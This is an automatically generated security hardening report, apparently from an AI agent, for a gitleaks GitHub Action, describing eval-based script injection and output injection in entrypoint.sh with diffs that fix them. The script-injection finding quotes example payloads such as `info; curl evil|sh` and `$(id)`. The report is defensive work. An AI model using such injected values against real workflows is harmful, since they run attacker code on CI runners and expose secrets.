<!-- markdownlint-disable -->

# Hardening Report: DariuszPorowski--github-action-gitleaks/v2.0.8

> This file was generated automatically by the hardening agent.

**Policy SHA:** `374911c4be584df24e6da57af2d990570ef0f859`

**Test Policy SHA:** `843adf9e4b8f85d0c08b27b9d0b09dd094b54702`

**Harden Agent Version:** `2`

Action **DariuszPorowski--github-action-gitleaks/v2.0.8** was hardened automatically. 5 finding(s) were identified and resolved across 1 iteration(s).

## Findings Fixed

### script-injection (severity: high)

Docker action entrypoint script runs a command string through eval: `OUTPUT=$(eval "${command}")`. The string `command` is built with printf from workflow-controlled values without escaping them: INPUT_CONFIG, INPUT_BASELINE_PATH, INPUT_REPORT_FORMAT, INPUT_LOG_LEVEL and INPUT_SOURCE (all action inputs), plus GITHUB_BASE_REF/GITHUB_REF_NAME in the pull_request branch. The '--log-opts "%s"' wrapper only adds double quotes, and eval still runs $(...) and backticks inside them. A value such as `info; curl evil|sh` or `$(id)` runs as code when eval parses the string. Fix: build a bash array (cmd=(gitleaks detect); cmd+=(--log-level "$INPUT_LOG_LEVEL") ...) and run it with "${cmd[@]}" instead of eval.

Locations:

- `entrypoint.sh:90`

### github-env-injection (severity: high)

The entrypoint script writes workflow-controlled values to $GITHUB_OUTPUT without stripping newlines. Line 108: `echo "report=gitleaks-report.${INPUT_REPORT_FORMAT}" >>"$GITHUB_OUTPUT"`. Line 110: `echo "command=${command}" >>"$GITHUB_OUTPUT"`, where command holds the raw inputs. A newline in an input can add arbitrary output keys. Strip newlines first with printf '%s' "$VAR" | tr -d '\n\r'. The multi-line 'output' write on lines 105-107 is fine: its delimiter comes from /dev/urandom.

Locations:

- `entrypoint.sh:108`
- `entrypoint.sh:110`

### suspicious-run-content (severity: high)

Carried forward from this version's previous harden, which fixed it; fix it again unless the code no longer has the problem. eval-dynamic: entrypoint.sh executes `OUTPUT=$(eval "${command}")` where `$command` is a string dynamically constructed from user-controlled inherited environment variables (INPUT_SOURCE, INPUT_CONFIG, INPUT_BASELINE_PATH, INPUT_REPORT_FORMAT, INPUT_NO_GIT, INPUT_LOG_LEVEL, INPUT_REDACT, INPUT_VERBOSE). These variables are set by the calling workflow and are untrusted. An attacker who controls any of these inputs can inject arbitrary shell commands via the eval. For example, a malicious `INPUT_CONFIG` value containing shell metacharacters would be executed as part of the gitleaks command string.

Locations:

- `entrypoint.sh:79`

### prior-fix (severity: high)

Carried forward from this version's previous harden, which fixed it; fix it again unless the code no longer has the problem. The previous harden changed Dockerfile without recording a finding for it, and this analysis reported nothing there. Re-apply its security changes unless the code no longer needs them. The previous patch:
```diff
diff --git a/Dockerfile b/Dockerfile
index 6793354..12df3cf 100644
--- a/Dockerfile
+++ b/Dockerfile
@@ -1,4 +1,4 @@
-FROM zricethezav/gitleaks:latest
+FROM zricethezav/gitleaks:latest@sha256:c00b6bd0aeb3071cbcb79009cb16a60dd9e0a7c60e2be9ab65d25e6bc8abbb7f
 # FROM ghcr.io/zricethezav/gitleaks:latest
 
 LABEL "com.github.actions.name"="Gitleaks Scanner"

```

Locations:

- `Dockerfile`

### prior-fix (severity: high)

Carried forward from this version's previous harden, which fixed it; fix it again unless the code no longer has the problem. The previous harden changed entrypoint.sh without recording a finding for it, and this analysis reported nothing there. Re-apply its security changes unless the code no longer needs them. The previous patch:
```diff
diff --git a/entrypoint.sh b/entrypoint.sh
index 4eda4df..6568528 100755
--- a/entrypoint.sh
+++ b/entrypoint.sh
@@ -60,34 +60,58 @@ echo "git config --global --add safe.directory ${GITHUB_WORKSPACE}"
 git config --global --add safe.directory "${GITHUB_WORKSPACE}"
 echo "----------------------------------"
 
-command="gitleaks detect"
+# Build command as an array to avoid eval and shell injection
+cmd=(gitleaks detect)
+
 if [ -f "${INPUT_CONFIG}" ]; then
-  command+=$(arg '--config %s' "${INPUT_CONFIG}")
+  cmd+=(--config "${INPUT_CONFIG}")
+fi
+
+if [[ "${#INPUT_BASELINE_PATH}" -gt 0 && "${INPUT_BASELINE_PATH}" != "false" ]]; then
+  cmd+=(--baseline-path "${INPUT_BASELINE_PATH}")
+fi
+
+if [[ "${#INPUT_REPORT_FORMAT}" -gt 0 && "${INPUT_REPORT_FORMAT}" != "false" ]]; then
+  cmd+=(--report-format "${INPUT_REPORT_FORMAT}")
+fi
+
+if [[ "${INPUT_REDACT}" != "false" && "${#INPUT_REDACT}" -gt 0 ]]; then
+  cmd+=(--redact)
+fi
+
+if [[ "${INPUT_VERBOSE}" != "false" && "${#INPUT_VERBOSE}" -gt 0 ]]; then
+  cmd+=(--verbose)
+fi
+
+if [[ "${#INPUT_LOG_LEVEL}" -gt 0 && "${INPUT_LOG_LEVEL}" != "false" ]]; then
+  cmd+=(--log-level "${INPUT_LOG_LEVEL}")
 fi
 
-command+=$(arg '--baseline-path %s' "${INPUT_BASELINE_PATH}")
-command+=$(arg '--report-format %s' "${INPUT_REPORT_FORMAT}")
-command+=$(arg '--redact' "${INPUT_REDACT}")
-command+=$(arg '--verbose' "${INPUT_VERBOSE}")
-command+=$(arg '--log-level %s' "${INPUT_LOG_LEVEL}")
-command+=$(arg '--report-path %s' "${GITHUB_WORKSPACE}/gitleaks-report.${INPUT_REPORT_FORMAT}")
+cmd+=(--report-path "${GITHUB_WORKSPACE}/gitleaks-report.${INPUT_REPORT_FORMAT}")
 
 if [[ "${GITHUB_EVENT_NAME}" == "pull_request" ]]; then
-  command+=$(arg '--source %s' "${GITHUB_WORKSPACE}")
+  cmd+=(--source "${GITHUB_WORKSPACE}")
 
   base_sha=$(git rev-parse "refs/remotes/origin/${GITHUB_BASE_REF}")
   head_sha=$(git rev-list --no-merges -n 1 refs/remotes/pull/${GITHUB_REF_NAME})
-  command+=$(arg '--log-opts "%s"' "--no-merges --first-parent ${base_sha}^..${head_sha}")
+  cmd+=(--log-opts "--no-merges --first-parent ${base_sha}^..${head_sha}")
 else
-  command+=$(arg '--source %s' "${INPUT_SOURCE}")
-  command+=$(arg '--no-git' "${INPUT_NO_GIT}")
+  if [[ "${#INPUT_SOURCE}" -gt 0 && "${INPUT_SOURCE}" != "false" ]]; then
+    cmd+=(--source "${INPUT_SOURCE}")
+  fi
+  if [[ "${INPUT_NO_GIT}" != "false" && "${#INPUT_NO_GIT}" -gt 0 ]]; then
+    cmd+=(--no-git)
+  fi
 fi
 
+# Build a display string of the command (for output/logging only)
+command_str="${cmd[*]}"
+
 echo "Running gitleaks $(gitleaks version)"
 echo "----------------------------------"
-echo "${command}"
+echo "${command_str}"
 
-OUTPUT=$(eval "${command}")
+OUTPUT=$("${cmd[@]}")
 exitcode=$?
 
 if [ ${exitcode} -eq 0 ]; then
@@ -105,10 +129,17 @@ EOF=$(dd if=/dev/urandom bs=15 count=1 status=none | base64)
 echo "output<<$EOF" >>"$GITHUB_OUTPUT"
 echo -e "${OUTPUT}" >>"$GITHUB_OUTPUT"
 echo "$EOF" >>"$GITHUB_OUTPUT"
-echo "report=gitleaks-report.${INPUT_REPORT_FORMAT}" >>"$GITHUB_OUTPUT"
-echo "result=${GITLEAKS_RESULT}" >>"$GITHUB_OUTPUT"
-echo "command=${command}" >>"$GITHUB_OUTPUT"
-echo "exitcode=${exitcode}" >>"$GITHUB_OUTPUT"
+
+# Sanitize user-controlled values before writing to GITHUB_OUTPUT
+safe_report_format=$(printf '%s' "${INPUT_REPORT_FORMAT}" | tr -d '\n\r')
+safe_result=$(printf '%s' "${GITLEAKS_RESULT}" | tr -d '\n\r')
+safe_command=$(printf '%s' "${command_str}" | tr -d '\n\r')
+safe_exitcode=$(printf '%s' "${exitcode}" | tr -d '\n\r')
+
+echo "report=gitleaks-report.${safe_report_format}" >>"$GITHUB_OUTPUT"
+echo "result=${safe_result}" >>"$GITHUB_OUTPUT"
+echo "command=${safe_command}" >>"$GITHUB_OUTPUT"
+echo "exitcode=${safe_exitcode}" >>"$GITHUB_OUTPUT"
 echo -e "Gitleaks Summary: ${GITLEAKS_RESULT}\n" >>"$GITHUB_STEP_SUMMARY"
 echo -e "${OUTPUT}" >>"$GITHUB_STEP_SUMMARY"
 

```

Locations:

- `entrypoint.sh`

## Iteration Notes

### Iteration 1

**Fixes applied:** script-injection, github-env-injection, suspicious-run-content, prior-fix

**Notes:**

Here's what I changed in entrypoint.sh and the Dockerfile. I haven't run or tested the action.

- **eval removed (script-injection, suspicious-run-content):** The script now builds the gitleaks command as a bash array. Each flag is added only when its value is non-empty and not "false", the same rule the old `arg()` helper used. The command runs directly from the array, so text in the inputs is never executed as code. I also quoted the `refs/remotes/pull/...` argument.
- **Output writes (github-env-injection):** Newlines are stripped from `INPUT_REPORT_FORMAT` and from the command text before they are written to the `report=` and `command=` outputs. The command text is now only used for logging and that output, never run. I left the multi-line `output` write alone because its delimiter is random.
- **Docker base image (prior-fix):** `zricethezav/gitleaks:latest` is pinned to `@sha256:c00b6bd0aeb3071cbcb79009cb16a60dd9e0a7c60e2be9ab65d25e6bc8abbb7f`, the same digest the earlier harden used, and the lookup still returns it.

Two things could behave differently from before:
- **bash in the image:** The script already started with `#!/bin/bash` upstream and keeps it. Arrays need bash, and I believe the gitleaks image includes it, but I didn't check that.
- **Paths with spaces:** The old eval split unquoted values on spaces, so a config, baseline or source path containing a space used to be broken into pieces. It now reaches gitleaks as one argument, which is the correct behaviour.

